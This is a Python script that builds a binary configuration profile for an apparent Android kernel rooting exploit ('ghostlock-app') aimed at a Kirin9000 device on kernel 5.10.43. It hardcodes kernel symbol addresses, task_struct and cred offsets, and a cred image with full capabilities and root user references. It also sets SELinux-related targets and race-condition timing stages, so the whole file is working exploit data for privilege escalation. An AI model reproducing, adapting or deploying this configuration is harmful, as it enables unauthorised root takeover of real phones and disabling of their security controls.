#!/usr/bin/env python3
"""Emit ghostlock-app v2 profile.bin with selectable route geometry.

usage: gen_bin.py <out.bin> <waiter_shift> <compact 0|1>
"""
import struct
import sys

TEXT = 0xffffffc010000000
SYM = {
    'init_task': 0xffffffc0136f4980,
    'init_cred': 0xffffffc0137048d0,
    'root_task_group': 0xffffffc013d2d780,
    'selinux_state': 0xffffffc013ebb068,
    'selinux_blob_sizes': 0xffffffc012821088,
    'security_hook_heads': 0xffffffc0128209f8,
    'nfulnl_logger': 0xffffffc0136e8a60,
    'loggers': 0xffffffc0136e8988,
    'root_user': 0xffffffc013703728,
    'init_user_ns': 0xffffffc013703510,
    'init_groups': 0xffffffc013704978,
    'empty_zero_page': 0xffffffc013d27000,
    'random_table': 0xffffffc013b5e5e8,
}
BOOT_ID = SYM['random_table'] + 4 * 0x40 + 8
LOGGERS_0_1 = SYM['loggers'] + 8
O = lambda n: SYM[n] - TEXT  # noqa: E731

OUT = r'E:\Kirin9000-43499\work\ghostlock-profile\pb_100000.bin'
SHIFT = 4
COMPACT = 1

route = [("waiter_shift", SHIFT)]
if COMPACT:
    route.append(("compact_waiter", 1))
route += [("enter_delay_us", 100000), ("timeout_us", 400000)]

SECTIONS = [
    ("meta", [("kernel_major", 5), ("recommend_shizuku", 0),
              ("fallback_route", 0), ("safe_mode", 0)]),
    ("task_struct", [
        ("prio", 0x124), ("normal_prio", 0x12c), ("sched_task_group", 0x2c0),
        ("pi_lock", 0x8d4), ("pi_waiters", 0x8e8), ("pi_top_task", 0x8f8),
        ("pi_blocked_on", 0x900), ("pid", 0x640), ("tgid", 0x644),
        ("atomic_flags", 0x608), ("real_cred", 0x7f8), ("cred", 0x800),
        ("comm", 0x810), ("tasks", 0x538), ("seccomp", 0x8b0)]),
    ("cred", [
        ("copy_size", 168), ("usage_offset", 0), ("usage_value", 256),
        ("caps_offset", 40), ("caps_count", 5), ("caps_value", 2199023255551),
        ("ref_count", 3),
        ("ref0_offset", 128), ("ref1_offset", 136),
        ("ref2_offset", 144), ("ref3_offset", 152),
        ("ref0_image", SYM['root_user']), ("ref1_image", SYM['init_user_ns']),
        ("ref2_image", SYM['init_groups']), ("ref3_image", SYM['init_groups'])]),
    ("offset", [
        ("init_task", O('init_task')), ("init_cred", O('init_cred')),
        ("empty_zero_page", O('empty_zero_page')),
        ("root_task_group", O('root_task_group')),
        ("selinux_enforcing", O('selinux_state')),
        ("selinux_blob_sizes", O('selinux_blob_sizes')),
        ("security_hook_heads", O('security_hook_heads')),
        ("slide_nfulnl_logger", O('nfulnl_logger')),
        ("slide_loggers_0_1", LOGGERS_0_1 - TEXT),
        ("slide_boot_id", BOOT_ID - TEXT)]),
    ("kernel", [("kernel_phys_load", 0x80000000),
                ("kernel_phys_offset", 0x80000000),
                ("kernelsnitch_collisions", 4), ("mm_struct_sz", 960)]),
    ("execution.recommended_cpus", [("main", 4), ("consumer", 5)]),
    ("execution.heap", [("prepare_max_attempts", 4),
                        ("prepare_timeout_ms", 240000),
                        ("kernelsnitch_timeout_ms", 60000)]),
    ("execution.race", [("route_wait_ms", 2000),
                        ("route_done_timeout_ms", 300000),
                        ("setup_settle_us", 100000),
                        ("state_poll_interval_us", 1000)]),
    ("execution.stages", [("w1_attempts", 15), ("w1_settle_us", 100000),
                          ("w1_scratch_repair_attempts", 3),
                          ("w2_attempts", 2), ("w2_settle_us", 100000),
                          ("w3_chain_rounds", 3), ("w3_attempts", 6),
                          ("w3_settle_us", 50000)]),
    ("execution.handoff", [("pre_dispatch_settle_ms", 2000),
                           ("module_poll_attempts", 30),
                           ("module_poll_interval_ms", 100),
                           ("enforce_poll_attempts", 200),
                           ("enforce_poll_interval_ms", 100)]),
    ("execution.consumer", [("max_calls", 3), ("burst_calls", 1)]),
    ("route.select_stack", route),
]

RELEASE = b'5.10.43'
MAGIC, VERSION, FRONTEND, BACKEND, ROUTE = 0x0D000721, 2, 1, 1, 2


def build():
    out = bytearray(struct.pack('<IHHHHH', MAGIC, VERSION, FRONTEND, BACKEND,
                                ROUTE, len(RELEASE)))
    out += b'\x00\x00'
    out += RELEASE
    out += struct.pack('<H', len(SECTIONS))
    for name, fields in SECTIONS:
        nb = name.encode()
        out += bytes([len(nb)]) + nb + struct.pack('<I', len(fields))
        for key, value in fields:
            kb = key.encode()
            out += bytes([len(kb)]) + kb + struct.pack('<Q',
                                                       value & 0xFFFFFFFFFFFFFFFF)
    return bytes(out)


blob = build()
open(OUT, 'wb').write(blob)
print('%s: %d bytes shift=%d compact=%d' % (OUT, len(blob), SHIFT, COMPACT))
